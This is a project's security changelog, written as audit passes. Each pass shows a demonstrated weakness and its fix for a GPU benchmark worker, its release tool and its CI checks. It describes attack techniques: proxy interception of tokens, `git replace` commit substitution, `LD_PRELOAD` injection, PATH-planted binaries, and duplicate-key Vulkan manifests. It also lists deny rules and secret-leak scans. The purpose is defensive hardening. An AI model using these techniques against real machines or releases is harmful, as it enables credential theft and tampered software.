Code audit, ninety-fifth pass. The last three hours were about what a program inherits from your shell. One more thing every HTTP library inherits: `http_proxy` / `https_proxy` / `all_proxy` (any case). Many company, school and shared machines set `http_proxy` for every account, and few people add `127.0.0.1` to `no_proxy`. httpx, like curl, then sends even `http://127.0.0.1:8000` to the proxy. Shown on 0.5.169 with the real worker and a recording "proxy" that answered like a coordinator, nothing listening on port 8000 on this machine:

- `GET http://127.0.0.1:8000/v1/coordinator/key` went to the proxy, and the worker printed "First contact: pinned coordinator key b83c-..." (the proxy's key), trusted because `127.0.0.1` counts as this machine (`first-contact-v1`).
- `POST .../v1/workers/register` carried the one-time code (`"enrollment_code": "bnhe_..."`) to the proxy in plain text, and the next request carried the new worker key (`Authorization: Bearer bnhw_...`).

Two promises broke at once: first contact on this machine is trusted because nobody else can answer there, and plain http to this machine is allowed because the bytes never leave it. Through a proxy, both are false. The operator tools built on `OperatorClient` (`challenge_pool issue|issue-leads|reclaim`, `rehearsal --url`, `submit send`) had the same gap for the operator token and hidden-test answers.

Now, for the worker and those tools (`app/net_route.py`):

- a coordinator on this machine (`127.0.0.1`, `::1`, `localhost`), and any coordinator over plain http (`--allow-plain-http`), is always reached **directly**: proxy settings from the environment are ignored for that one host;
- https to another machine still uses your proxy settings exactly as before (a proxy only sees an encrypted tunnel there, the certificate is checked and jobs are signed), and so does everything else (the model download, the vulnerability check);
- certificate settings (`SSL_CERT_FILE`, `SSL_CERT_DIR`) aren't touched by this rule; since 0.5.171 `ca-file-v1` (section above) checks that other accounts can't change them;
- when a proxy setting would have applied (set, and `no_proxy` doesn't already list the host), one line says so before anything is sent: `Note (proxy-env-v1): HTTP_PROXY is set, but this machine is reached directly, ...`. It names the variable, never its value (a proxy address can hold a user name and password).

If your network only lets plain-http test-lab traffic out through a proxy, the worker now fails to connect instead of sending the key through it; use https for that coordinator.

**Proof:** `tests/test_proxy_env.py`, 41 tests with real HTTP servers on this machine (a coordinator stand-in and a recording "proxy" that answers as an impostor). With the wiring in the worker and `OperatorClient` taken back out, **10 fail**: 9 show the hole above (the worker through `http_proxy`, `HTTP_PROXY`, `all_proxy`, `ALL_PROXY`; the worker pinning nothing when nothing listens here; `OperatorClient` through three variables; caller-given routes kept) and 1 is this section. One more test takes the rule out on purpose and shows the old behaviour end to end (proxy key pinned, code and key read). Broke the fix on purpose 14 ways: **14 of 14 caught**.

**Limits:** it decides which requests may use a proxy; it can't make a proxy you chose for https honest beyond what TLS and the signed jobs already check. A proxy configured outside the environment (a system-wide transparent proxy, a firewall rule) isn't seen. Nothing ran on a GPU.

## What git sees when a release is made (0.5.169, `release-git-env-v1`)

Code audit, ninety-fourth pass. Last hour kept your shell's secrets and loader settings away from a recorded test. The question next door: which other tool starts a program with your whole shell? `python -m app.release make` (0.5.166 dropped only the `GIT_*` variables), and the program it starts, git, has one more way to be told "read this object instead of that one". Shown on 0.5.168 on the cloud machine:

- **Another commit's files under this commit's id.** `git replace <honest commit> <other commit>` (a replacement is just a ref under `refs/replace/`, so a copied folder, a tarball or a shared checkout can carry one), then a checkout: `git status` clean, `git rev-parse HEAD` still the honest id (`5bd9f98...`), but `git ls-tree` listed the other commit's files. `release.json` said "commit 5bd9f98" and listed the sha256 of the other bytes (`886b67...` = `evil`). A signer who looks up 5bd9f98 on GitHub sees honest code and signs something else. Replacing a commit's tree works the same way; a `core.useReplaceRefs=true` line in the repo's config can't be overridden by the old code either.
- **Extra code inside every git.** A small library in `LD_PRELOAD` wrote a line from inside each git `make` started (three per release). `HOME`/`XDG_CONFIG_HOME` chose whose git settings applied, and `OPERATOR_TOKEN` and other secrets were handed on.

(Swapping the object's *file* under `.git/objects` is not a hole: git 2.43 checks the hash of every commit and tree it reads, and `make` hashes every file itself.)

Now git runs with `--no-replace-objects` (it wins over the repo's `core.useReplaceRefs`) and an allow-listed environment: PATH (absolute entries only), `LC_ALL=C` and `GIT_NO_REPLACE_OBJECTS=1`, nothing else. A set `LD_PRELOAD`/`LD_AUDIT` is refused before any git runs, with how to clear it; it is already in your shell, so it also loaded into the Python running `make`, which is why the answer is "fresh terminal", not "skip it". `make` names any replacements it ignores before it checks the files, so a refusal ("the file on disk is not the committed one") comes with its reason on screen. The list of loader variables now lives in one place (`app/run_files.py`), shared with `gpu_run`.

**Proof:** `tests/test_release_git_env.py`, 19 tests. On 0.5.168 (with the shared loader list added so the file can load) **18 fail and 1 passes**; the one is a guard (a clean checkout gets no note). 8 of the 18 show a real hole above (replaced commit, replaced tree, the repo's config switching replacements on, an honest checkout refused because of a replacement, git started with `LD_PRELOAD` set, and every git call getting the whole environment, including one with a real compiled library); the rest fail because the new helpers, the note or the docs don't exist there. Broke the fix on purpose 11 ways: **11 of 11 caught**.

**Limits:** guards against what a checkout carries and what your shell hands on, not against root or anything already running as you. It still proves the release equals the commit, not that the commit is the one on GitHub. Nothing ran on a GPU.

## What a recorded test inherits from your shell (0.5.168, `run-env-v1`)

Code audit, ninety-third pass. Last hour moved the one-time code off the command line and into the environment. The question next door: which programs *inherit* that environment? llama-cli already got an allow-list (`llm_runner.child_env`) and the rig inventory a bare one, but `python -m app.gpu_run`, the Phase 3 recorder, handed the program under test **everything** in your shell. Shown on 0.5.167 on the cloud machine:

- **A token in the shell ended up in the report.** With `OPERATOR_TOKEN` exported, a test program that prints its environment (`env`, a debug build, a crash dump) put the token into `output.stdout_tail`, in a file made to be shared as Phase 3 evidence.
- **The one-time code was accepted as `--env`.** `gpu_run` kept its own copy of the "looks like a secret" rule, without `CODE`, so `--env BNH_ENROLLMENT_CODE=...` ran and the code was saved in `command.env`.
- **Code the report never named ran.** With `LD_PRELOAD` set, the system loader put an extra library into the program. The report says it names "exactly which files were used", but only the program and its argument files were hashed.
- **Settings that pick the card left no trace.** A `GGML_VK_VISIBLE_DEVICES` (or `VK_ICD_FILENAMES`, `LD_LIBRARY_PATH`) left in the shell decided which card and driver did the work, and someone repeating the run from the report couldn't know.

Now:

- **One rule for secret-looking names**, `settings_names.looks_secret` (`TOKEN`, `SECRET`, `PASS`, `KEY`, `CREDENTIAL`, `AUTH`, `COOKIE`, `CODE`), used by `gpu_run` and `llm_runner` alike. `--env` with such a name is refused.
- **Secret-looking variables are held back** from the test program. The report lists their names (the project's own, like `OPERATOR_TOKEN`, first; at most 64) and a count in `command.held_back_env`, never their values, and the screen shows up to 8 names.
- **`LD_PRELOAD` and `LD_AUDIT` are refused** (in your shell or as `--env`) before any card is locked or anything runs; the message names the variable and says to `unset` it, without repeating its value. An empty one loads nothing and is simply dropped.
- **Inherited settings that change what runs are recorded** with their values in `command.inherited_settings` (names starting `LD_`, `VK_`, `GGML_`, `LLAMA_`, `MESA_`, `RADV_`, `AMD_`, `HIP_`, `ROCR_`, `ROC_`, `HSA_`, `CUDA_`, `OMP_`, `PYTHON`; at most 64, each value cut to 1,024 characters, undecodable bytes shown as `\ufffd`, home folders and the host name blanked like the rest of the report). A finding says which were recorded and to set the same ones when repeating the run. A value you pass with `--env` stays in `command.env` only.
- `phase3_check` doesn't read the new fields, so old and new reports are checked the same way; its "same test" grouping still ignores device settings on purpose (the same test is meant to run on each card).

**Proof:** `tests/test_run_env.py`, 41 tests. On 0.5.167 (with a shim that feeds each test's environment in, since the hook is new) **38 fail and 3 pass**; the 3 are guards (names the old rule already refused). About 13 of the 38 show a real hole above; the rest fail because the new report fields or the shared helper don't exist there. Broke the fix on purpose 19 ways: **19 of 19 caught**.

**Limits:** guards against secrets leaking into a shareable report and against code or settings the report can't name; it doesn't stop a program you chose to run from reading your files (it runs as you). `/etc/ld.so.preload` (system-wide, root's) and libraries found through the program's own settings (`RPATH`) are not hashed. A test that really needs a secret (a download token) can't get one: download first, then record. Nothing ran on a GPU.

## Secrets never go on a command line (0.5.167, `cmdline-secret-v1`)

Code audit, ninety-second pass: the last passes asked who else on the machine can change the files a rig runs. This one asks what they can simply **read**. Every account on a Linux machine can read every running program's command line (`ps`, `/proc/<pid>/cmdline`) for as long as it runs. Shown on 0.5.166 on the cloud machine with the Quick start's own commands, a coordinator that never answers, and a second account (`nobody`) running `ps`:

- **The one-time code.** The Quick start started the worker with the code after `--enrollment-code`, so `nobody` read it while the worker fetched the coordinator key, and for the rest of its run. A code works once: whoever sends it first gets the rig's place under the owner label it was made for, and the real rig is told the code was used.
- **The operator token.** The Quick start and the incident plan gave curl the token as a header argument, so `nobody` read the master key for as long as the request took (a slow or stuck coordinator makes that seconds).

Now:

- **The worker refuses the code typed on its command line** (exit 1, nothing sent, nothing saved, the code never repeated). It reads it from `BNH_ENROLLMENT_CODE` (in front of the command, `BNH_ENROLLMENT_CODE="$CODE" python demo_worker.py ...`, or in `.env`): a process's environment is readable only by its own account and root. Or `--enrollment-code -` reads it from standard input, asked for without echo on a terminal, one line, at most 200 characters, and only when the rig has no key yet. `-` wins over the environment.
- **The docs pipe the token into curl**: `printf 'X-Operator-Token: %s\n' "$OPERATOR_TOKEN" | curl -s -H @- ...`. `printf` is part of the shell, not a separate program, so the token is never any program's argument; `-H @-` makes curl read the header from the pipe (curl 7.55 or newer).
- **A scan keeps it that way**: every doc, workflow and the worker's own notes are checked for a token header given to curl as an argument or a code after `--enrollment-code` (the build log is history and quotes the old commands, so it isn't scanned).

The project's own tools already kept secrets off the command line: operator tools and `submit` read their tokens from the environment or `.env`, llama-cli gets its prompt in a private file (`llm-run-v1`), and keys are files.

**Proof:** `tests/test_cmdline_secret.py`, 20 tests; **15 fail on 0.5.166**. The 5 that pass are guards: the environment already worked (two of them run a real worker process and read its `/proc` entries: the code is not in its command line, and the command line is open to everyone while the environment is not), a rig with a key never reads standard input, and the scan really catches the old lines. One root-only test does it with a real second account: `nobody` sees the worker in `ps` but not the code, and is refused its environment. Broke the fix on purpose 10 ways: **10 of 10 caught**. The Quick start still runs word for word in CI.

**Limits:** a code already typed on a command line has already been shown; the refusal teaches the safe habit and the message says to use the code right away (it works once) and to tell the operator if it was already used. Shell history keeps what you type, so typing the code itself in front of the command leaves it in your own history file (only you can read it); `--enrollment-code -` avoids that. Root and anything running as you can still read the environment. Systems that hide other users' processes (`hidepid`) were already safe; most aren't set up that way.

## Which `git` a release runs, and whether it really matches its commit (0.5.166, `release-git-v1`)

Code audit, ninety-first pass: the same "which file really runs?" question, asked of the last tool that starts a program by name. `python -m app.release make` lists the committed files, hashes them and writes the commit id into `release.json`, so signers sign "these bytes are commit X". It ran whichever `git` came first on your PATH, with your `GIT_*` variables, and trusted `git status` to say nothing was uncommitted. Shown on 0.5.165 on the cloud machine:

- **A planted `git` ran.** With a `.` or empty entry in PATH, a `git` file in the folder `make` was started from ran as the signer (the hole `tool-path-v1` closed for the rig tools).
- **Edits git was told to ignore went into the release.** After `git update-index --skip-worktree` (also used by sparse checkouts) or `--assume-unchanged` on a file, then an edit, `git status` said "clean" and `release.json` listed the edited bytes under the old commit.
- **A clean filter in the repo's own config** (`filter.<name>.clean`) made an edited file look committed, and `git status` ran the filter program. An fsmonitor hook (`core.fsmonitor`) ran too.
- **`GIT_DIR`, `GIT_WORK_TREE`, `GIT_INDEX_FILE`** left in the environment pointed git at another repository; `GIT_CONFIG_COUNT`/`KEY`/`VALUE` added settings such as an fsmonitor hook.

Now `git` is found the `tool-path-v1` way (absolute PATH entries only, a copy that passes `run-files-v1`; copies passed over are printed as notes), runs without any `GIT_*` variable and with `core.fsmonitor=false`, and is only asked for data (`rev-parse`, `ls-tree`, `ls-files -s`), never `status`. Each committed file is read once and hashed two ways: sha256 for the manifest and the way git names a file (its blob id), which must equal the commit's. So the release matches its commit **byte for byte**, whatever the index or a filter says. Still refused, now naming each file: a file edited, missing, staged but not committed (including an unfinished merge), reached through a linked folder, a submodule, or a symlink. A SHA-256 git repository is refused plainly (the release format records a 40-character commit id).

**Proof:** `tests/test_release_git.py`, 23 tests; **21 fail on 0.5.165**: 14 because of a real hole above, 7 because the old code refused the case with a vaguer message that didn't name the file. The 2 that pass are guards (an honest release matches `git show HEAD:<file>` byte for byte; `--root` on a subfolder lists only that folder). Each test builds its own PATH (a private folder with a link to the real git), so the result doesn't depend on what the machine has installed. Broke the fix on purpose 13 ways: **13 of 13 caught** (the first round caught 12; a modify/delete merge conflict test was added for "ignore the merge stage").

**Limits:** guards against other accounts, the folder you're standing in, settings in the repo and leftover environment variables, not against root or anything already running as you. Git's own files (`/usr/lib/git-core`) are trusted as installed. It proves the release equals the commit, not that the commit is the one on GitHub: signers still check the commit id themselves.

## Which `lspci`, `vulkaninfo` and `uname` the rig tools run (0.5.164, `tool-path-v1`)

Code audit, ninetieth pass: the follow-up to 0.5.163's question "which file really runs?", asked of the last two tools that start a program by name. `python -m app.hw_inventory` (the rig inventory) and `python3 -m app.gpu_probe_cli` (the volunteer probe on /contribute) start `uname -r`, `lspci -nnk` and `vulkaninfo --summary`, and looked those names up on your PATH as-is. Shown on 0.5.163 on the cloud machine, each with a fake that prints a marker:

- **A `.` in PATH** (`PATH=.:/usr/bin:/bin`): a `vulkaninfo` file in the folder the tool was started from ran.
- **An empty PATH entry** (`PATH=/usr/bin:/bin:`, an easy slip: `export PATH=$PATH:$EXTRA` with EXTRA empty leaves one). An empty entry means "the folder you're in", so the same planted `vulkaninfo` ran.
- **A PATH folder other accounts can write** (a shared tools folder after `chmod 777`): another account's `lspci` there ran.

Each ran as the person running the tool, which on a rig is the account holding the worker key, and a faked inventory is also faked Phase 3 evidence.

Now only absolute PATH entries are searched, and a copy is used only when `run-files-v1` finds nothing wrong with it: a regular file, owned by you or root, that nobody else can change, in folders nobody else can change (a sticky folder like `/tmp` is fine for your own file). Copies passed over are skipped, not fatal: the next safe one on PATH runs. The program gets only the absolute PATH entries. The inventory's `commands` entries now also hold `program` (the file that ran, or `null`) and `skipped` (one line per copy passed over, saying why and what to fix), and each skipped copy becomes a warning finding. When every copy was passed over, the inventory says so instead of "isn't installed", and the probe's `reason` names them. `phase3_check` ignores the two new fields, so old and new inventories are read the same.

**Proof:** `tests/test_tool_path.py`, 19 tests; **18 fail on 0.5.163** (the other is a guard that a fake in a safe folder really runs, so "the planted one never ran" means something). They cover `.`, empty entries at the start, middle and end, a relative folder, a safe copy after a relative entry, the PATH the program receives, a folder or file others can write, a file another account owns (root-only test with the real `nobody` account), a sticky folder, a link to the system `uname`, the plain system folders, the inventory and probe reports, and the probe run as a real process from a folder holding a planted `vulkaninfo`. Broke the fix on purpose 9 ways: 9 of 9 caught (the first round caught 8; the findings test now requires the passed-over file's own path).

**Limits:** this guards against other accounts and the folder you're standing in, not against root or anything already running as you. A copy in your own folder that you made writable only to yourself is trusted. Linux only, like the inventory. Nothing ran on a GPU.

## How the rig tools run `lspci`, `vulkaninfo` and `uname` (0.5.223, `rig-commands-v1`)

Code audit, hundred-and-twenty-seventh pass. 0.5.222 fixed "a time limit that stops only the shell" in the Kaggle notebook; this pass looked for the same mistake in the project's own code. The worker's llama-cli, `gpu_run` and the GPU-or-CPU device check already ran their programs in their own process group. `app.hw_inventory.run_command`, which the rig inventory (the first thing you run on the RX 470 rig) and the volunteer probe on /contribute use, did not: it was `subprocess.run(capture_output=True, text=True, timeout=20)`. Shown on 0.5.222 with honest-but-odd stand-ins for the three programs:

- **One byte that isn't UTF-8 crashed the inventory.** A device or driver name with such a byte gave `UnicodeDecodeError` and no report at all.
- **At the time limit only the program itself was stopped.** Anything it started kept running, and everything it had printed was thrown away (the report said `TimeoutExpired`).
- **A program that finished was reported as timed out** when a child it left in the background still held its output: 20 s of waiting, output lost, the child left running.
- **All output was held in memory before being cut.** A stand-in printing 400 MB took the tool to 1.1 GB to keep 20,000 characters.
- **The cut kept the end of `lspci -nnk`.** The graphics cards are usually listed first (`01:00.0`), so on a board with many PCI devices (about 90 or more) the inventory would have said "lspci sees no AMD graphics card": false Phase 3 evidence.
- **The program could read your terminal** (stdin wasn't closed), and **a program stuck in the kernel** after being killed (a hung GPU driver can do this) would have held the tool forever, because Python then waits with no limit.

Now each command runs in its own process group with stdin closed. Each output stream is read as it arrives, up to 1 MiB (more stops the program: `printed more than 1024 KiB, so it was stopped`). When the program ends, or at its time limit, the whole group is stopped, and every wait after that is limited to 5 s, so nothing can hold the tool. Bytes that aren't UTF-8 become `�`. The whole stdout is parsed; the saved report still keeps 20,000 characters, now from the start, and a finding says when it trimmed. Anything that didn't finish cleanly has no exit code, so it never counts as a working command, and its finding reads `` `vulkaninfo --summary` didn't finish: stopped after 20 s, its time limit, with everything it started `` instead of `failed (exit None, TimeoutExpired)`. What it printed before being stopped is kept.

**Proof:** `tests/test_rig_commands.py`, 18 tests with stand-in programs, checking through `/proc` that nothing they started is left running. **16 fail on 0.5.222** (6 of those because they lower the new limits, which don't exist there; the 400 MB flood was shown separately above). The 2 that pass guard what must stay the same: a normal command, and a failing one keeping its exit code and error text. Broke the fix on purpose 20 ways (strict decoding, no process group, killing only the program, no stop after a normal exit, unlimited waits, no cap, cap off by one, stdin left open, the tail kept again, Ctrl-C skipping the stop, ...): the first round caught 19; the miss (stdin left open) passed because pytest's own stdin is empty, so that test now puts typed text on stdin first. **20 of 20 caught.**

**Limits:** a process that moves itself out of the group (`setsid`) and keeps the output open isn't stopped; the tool stops waiting for it after 5 s and marks the command as not finished. A program stuck in the kernel can't be stopped by anyone; the tool says so and moves on. `release make`'s `git` calls now run the same way (0.5.224, `release-git-run-v1`, next section). Linux only, like the inventory. Nothing ran on a GPU.

## How `release make` runs git, and what it says when git fails (0.5.224, `release-git-run-v1`)

Code audit, hundred-and-twenty-eighth pass. 0.5.223 ended with one place left where the project's own code started a program with plain `subprocess.run`: the `git` calls in `python -m app.release make`, the step a release signer runs before signing. Shown on 0.5.223:

- **A hung git ended `make` with a traceback,** `subprocess.TimeoutExpired`, after 60 s, and only git itself was stopped: a stand-in git that left a child in the background left it running.
- **A committed file whose name isn't UTF-8** (for example `caf\xe9.txt`, made on a machine set to Latin-1) **crashed `make`** with `UnicodeDecodeError` and a traceback.
- **Every git failure read "is not inside a git checkout".** Also for a checkout that has no commits yet (fresh `git init`), and for a damaged one (a broken object file), so the signer was sent looking in the wrong place.
- Smaller: git's output was held in memory with no limit, and the commit id git printed was only checked for length (40 characters), not that it is hex.

Now git runs the `rig-commands-v1` way (same code, `hw_inventory._run_capped`, which gained a per-call output limit): its own process group, stdin closed, at most 64 MiB per output stream (this repo's `ls-tree -r` prints about 0.1 MB), 60 s per call, and the whole group stopped at the end. Each failure is one line:

```
/path: this checkout has no commits yet; commit the files first, then make the release from that commit
release-git-run-v1: `git ls-tree` failed in /path (exit 128): fatal: ... The checkout may be damaged or unfinished; `git fsck` checks it
release-git-run-v1: `git rev-parse` didn't finish: stopped after 60 s, its time limit, with everything it started. Nothing was written; ...
`caf\xe9.txt`: this committed file name isn't UTF-8 text (release-git-run-v1); release.json lists names as UTF-8, so rename it (`git mv`), commit, and make the release again
```

What git said is cut to 200 characters, prefers its `fatal:` line, and has control characters replaced by `?` (a file name in git's message could otherwise carry terminal escape codes). "Not inside a git checkout" and "another account owns this folder" read as before. The commit id must be 40 hex characters before it is handed back to git; a 64-character one still gets the "only SHA-1" message.

**Proof:** `tests/test_release_git_run.py`, 16 tests with the real git and stand-ins, checking through `/proc` that nothing a hung stand-in started is left running. **11 fail on 0.5.223** (honest note: 3 of those fail because they set the new limits, which don't exist there; the hang itself was shown separately, 60 s then a traceback). The 5 that pass guard what must stay the same: outside a checkout, the SHA-1-only message, no terminal input, an honest release, UTF-8 names. Broke the fix on purpose 16 ways (each message branch removed, the stderr pick, the escape cleaning, the 200-character cut, no output limit, no time limit, length-only commit check, non-ASCII fields accepted, names decoded loosely, stdin left open, no group stop, a timeout read as empty output, ...): the first round caught 15; the miss was stdin left open, the same reason as 0.5.223 (pytest's own stdin is empty), so that test now puts typed text on stdin first. **16 of 16 caught.**

**Limits:** git itself is trusted once `release-git-v1` has found a safe copy; this is about a git that hangs, floods or fails, not a hostile one. POSIX only (the tests skip elsewhere). Nothing ran on a GPU.

## How `challenge_pool add` reads your file of new hidden tests (0.5.225, `test-file-v1`)

Code audit, hundred-and-twenty-ninth pass. `python -m app.challenge_pool add --pool ~/bnh-private/tests.json --file new-tests.jsonl` is where every hidden-test answer comes from, and an answer stored wrong marks honest rigs as cheaters. It read the file with `read_text().splitlines()` and a plain `json.loads` per line. Shown on 0.5.224 with the real command:

- **A key written twice was stored as the last copy.** `{"payload": "y", "payload": "x", ...}` was added as `x`; the same goes for `"expected_result": "old answer", ..., "expected_result": "new answer"`, and an `llm:generate` answer passes its verifier whatever it says (only an empty or too-long one fails), so nothing caught it. Python keeps the last copy, other tools (and your eye) often the first.
- **A test was cut in two at U+2028, U+2029 or U+0085.** JSON allows those characters as they are inside text, and `json.dumps(..., ensure_ascii=False)`, `jq` and JavaScript write them that way, but `splitlines()` splits there. A prompt pasted from a web page with one of them was lost as "skipped line 1: not a JSON object / skipped line 2: not a JSON object", and every line number after it was one off from your editor.
- **A traceback** for a file saved as Latin-1 or Windows-1252 (`UnicodeDecodeError`), a number with 5,000 digits (`ValueError: Exceeds the limit (4300 digits)`) or a line nested 100,000 brackets deep (`RecursionError`).
- Smaller: a file saved with a byte-order mark (old Windows Notepad) lost its first test as "not a JSON object", so did any line with a typo (no hint where), a named pipe was reported as a file that "doesn't exist", and the file had no size limit. The pool file itself, if edited by hand, gave a traceback for the same numbers and nesting, and took a key written twice as the last one.

Now the file must be a regular file of at most 64 MiB (`MAX_TEST_FILE_BYTES`), read once; it is split at newlines only (a `\r` before one is dropped, so Windows files work); a leading byte-order mark is ignored; and each line is read with the same rules as `json_file` (no key twice, no `NaN`/`Infinity`, no number that turns into infinity or has 4,300+ digits, at most 32 levels deep). A line that breaks a rule is skipped with the reason, never its contents, and the rest of the file is still added:

```
Added 1 test(s); 4 ready in the pool.
  skipped line 2: key expected_result appears twice in one object; keep only the one you mean
  skipped line 3: broken JSON at column 41 (Expecting ':' delimiter)
  skipped line 5: not UTF-8 text (byte 42 of the line); save the file as UTF-8
  skipped line 6: a number with 4,300 or more digits
```

A missing file, a pipe or folder, or a file over the limit stops with one `Refusing:` line before anything is added. A hand-edited pool file that breaks the same rules gets `<pool> isn't a readable pool file: ...` instead of a traceback.

**Proof:** `tests/test_test_file.py`, 26 tests through the real `add` command (plus `status` for the pool file), each also checking that nothing printed contains the test's prompt or answer. **22 fail on 0.5.224** (honest note: 4 of those fail on the wording only, because the old code already skipped those lines for another reason: `1e400`, `NaN` and `-Infinity` in `answer_model_sha256`, and a line nested 33 deep; 1 more only because it switches off a depth check the old code didn't have). The 4 that pass guard what must stay the same (an ordinary file, Windows line endings, a missing file, a folder). Broke the fix on purpose 16 ways (text `splitlines()` back, no duplicate-key check, no BOM handling, no depth check, `NaN` or `1e400` let through, bad lines handled as before, a plain read (pipe), no size cap, the pool read with `json.loads`, no `RecursionError` catch, and each reason's wording): the first round caught 14. The plain-read break made the pipe test hang instead of fail, so that test now runs in a thread with a 5 s limit; and the `RecursionError` catch sits behind the depth check, so a new test switches the depth check off to reach it. **16 of 16 caught** after that. (A 17th break, splitting the *bytes* with `splitlines()`, isn't caught and isn't a gap: bytes split only at `\n` and `\r`, and a raw `\r` can't be inside JSON text.)

**Limits:** this is about reading the file correctly. Whether an answer is *right* is still yours to make sure of (make answers with the pinned model file, `answer-model-v1`). POSIX for the pipe test. Nothing ran on a GPU.

## The files CI trusts from the repo are read strictly (0.5.226, `repo-json-v1`)

Code audit, hundred-and-thirtieth pass. `licenses.json` (the allowed licenses and each locked package's license) and `vuln-exceptions.json` (known security problems a person accepted) decide whether CI passes, and CI runs on pull requests from anyone. `deps_check` and `vuln_check` read them with a plain `json.loads(path.read_text())`, so **the person reviewing a pull request and the checker could read the same file differently**. Shown on 0.5.225 with the real commands:

- **A second list at the bottom won.** A `licenses.json` with a second `"allowed"` list at the end (the same list plus `AGPL-3.0-only`) was checked against the second one. A `vuln-exceptions.json` that reads `"exceptions": []` at the top and has a second `"exceptions"` list at the bottom used the bottom one: an exception nobody reviewed. The same goes for a key written twice inside one entry (`"license"`, `"expires"`).
- **One package under two spellings.** `Annotated_Doc` and `annotated-doc` are the same package to pip; the checker quietly kept whichever came last, so a refused license could sit next to an allowed one.
- `NaN` was taken as a value; a file nested 100,000 brackets deep ended in a `RecursionError` traceback; a named pipe given as `--licenses`, `--exceptions` or `--lock` hung forever; and there was no size limit.

Now both files go through the same strict reader as reports from strangers (`json_file`): a regular file of at most 4 MiB (`MAX_REPO_FILE_BYTES`), strict UTF-8, no key twice, no `NaN`/`Infinity` or huge numbers, at most 32 levels deep. `licenses.json` listing one package under two spellings is refused with both names. `requirements.lock` and `requirements.txt` are read the same bounded way (a pipe is refused, bad UTF-8 is one line). Every refusal is exit 2 with one `error:` line, before anything is checked or any PyPI lookup is made:

```
error: licenses.json .../licenses.json is not plain JSON (key allowed appears twice in one object)
error: licenses.json lists annotated-doc twice (as Annotated_Doc and annotated-doc); keep one entry
```

A missing `vuln-exceptions.json` still means "no exceptions"; a folder or anything else that isn't a readable file stops the check instead. The coordinator's own key history (`<key>.history.json`) is read the same way, and a broken one is a plain `RotationError` instead of a traceback (it was already signature-checked, so this is about crashing and hanging, not forging).

**Proof:** `tests/test_repo_json.py`, 27 tests through the real `deps_check lock` and `vuln_check` commands (with a stand-in PyPI that counts lookups: a refused file must make none) and the real history loader. **24 fail on 0.5.225** (honest note: 6 of those fail on wording only, because a byte-order mark, bad UTF-8 or a folder already gave a one-line error there, just without the file's name or the fix; 1 more only because it pins the new limit. The other 17 are real: a wrong value used, `NaN` taken, a traceback, a hang, no size limit). The 3 that pass there guard what must stay the same: the real `licenses.json` passes, and a missing exceptions or history file means none. Broke the fix on purpose 14 ways (each file back to a plain `json.loads`, the strict parse dropped, the spelling check off or without pip's name rules, the lock and requirements read without limits or as Latin-1, the size limit raised, a history error left as a raw error, ...): the first round caught 12. The raised size limit wasn't caught because the too-big test builds its file from the limit itself, so a new test pins the limit. The other miss, "any OS error means no exceptions", is not a gap: the strict reader already turns every other OS error into a refusal before that line, and a new test checks that a folder stops the check. **13 of 14 caught; the 14th can't change behaviour.**

**Limits:** this makes the two files read the same way by people and by the checker. Whether an exception or a license entry is *right* is still for the reviewer. POSIX for the pipe tests. Nothing ran on a GPU.

## Vulkan manifests read the way the loader reads them (0.5.227, `loader-json-v1`)

Code audit, hundred-and-thirty-first pass. `gpu-files-v1`, `gpu-home-v1` and `gpu-settings-v1` check every Vulkan driver manifest, layer manifest and loader settings file llama-cli's loader would open, and the library each one names. They read those files with Python's `json.loads`, but **the Vulkan loader reads them with its own JSON reader (cJSON), and the two disagree**:

- **A key written twice.** Python keeps the last copy; the loader keeps the first. Shown on 0.5.226 on this machine with the real loader (libvulkan 1.3.275) and a stand-in llama-cli: a driver manifest of the owner's own, in a safe folder, with `"library_path": "/tmp/.../shared/libvk_fast.so"` above `"library_path": "libvulkan_radeon.so"` (a new line pasted above the old one instead of replacing it). `gpu_files.problems` said `[]`; `llm_runner.run` started llama-cli; the loader opened the first library, planted by another account in the shared folder, and its code wrote the hidden-test prompt to a file.
- **Case.** Since 2024 the loader (from its source) matches keys without regard to ASCII case, so `"Path"` is `"path"` and `"Layers"` is `"layers"`. A settings file entry written `"Path": "/tmp/shared/layer.json"` was skipped by the check (it looked for `"path"`) and would be loaded by a newer loader. (1.3.275 still matched case exactly, so this part is from the source, not a run.)
- **`\u0000`.** 1.3.275 drops it; newer loaders end the text there. Either way `"library_path\u0000old"` is not the key Python sees.
- **Keys after a lone `"layer"`.** In a manifest with one `"layer"` (no `"layers"` list), the loader reads `"layer"` *and every key after it* as layers, whatever their names. The check looked only at `"layer"`.

Now every one of those files goes through one reader: a key that appears twice in one object, with ASCII letters compared without regard to case, is refused; a `\u0000` or a lone `\ud800`-`\udfff` escape in any key or text is refused; keys are then looked up without regard to case; and in a single-`"layer"` manifest every object after `"layer"` that names a `library_path` is checked as a layer too. Letters outside A-Z are not folded (the loader's `tolower` doesn't either). The message names the file and the key, cleaned and cut to 40 characters:

```
gpu-files-v1: the Vulkan driver manifest (.../icd/radeon_icd.json): the key "library_path" appears twice in one object; the Vulkan loader uses the first copy and this check would read the last, so keep only the one you mean (loader-json-v1)
```

**Proof:** `tests/test_loader_json.py`, 24 tests through the real `gpu_files.problems`, `home_problems`, `settings_problems` and `llm_runner.run`, 2 of them with the real Vulkan loader and a compiled planted library (skipped without libvulkan and a C compiler): one shows the loader really opens the first copy, the other that the run is now refused before llama-cli starts and nothing is written. **18 fail on 0.5.226** (honest note: 2 of those fail on wording only, a `\u0000` inside a library path and a lower-case `"icd"` section, which 0.5.226 already refused with a vaguer reason). The 6 that pass guard what must stay the same. 15 deliberate breaks of the fix (no case folding, Python's full `lower()`, last copy kept, keys or values or `\u0000` or half characters let through, keys kept as written, no followers of `"layer"`, followers read even beside `"layers"`, followers without a library, names not cleaned or not cut, either file type back on plain `json.loads`): **15 of 15 caught** on the first round.

**Limits:** this makes the check and the loader read the same file the same way; it doesn't re-check root's own system manifests (see `gpu-files-v1`). The case rule follows the loader's current source; only 1.3.275 ran here. Nothing ran on a GPU.

## Relative paths to llama-cli and the model (0.5.163, `run-paths-v1`)

Code audit, eighty-ninth pass. llama-cli is started inside a private temporary folder (so the prompt file can be private, `llm-run-v1`), but the worker handed it `LLAMA_CLI` and `MODEL_DIR/<file>` exactly as they were set. A relative path is read from the folder a program runs in, so inside the temporary folder it pointed at nothing. Shown on 0.5.162 with a fake llama-cli that, like the real one, has to open the model it is given:

- **The documented setting failed every AI job.** With `MODEL_DIR=./models` (the Quick start line above and `.env.example`), the worker hashed the right file and said "1 model(s) ready", then llama-cli was told `-m models/tiny.gguf` inside the temporary folder: `llama-cli exited 1` on every job.
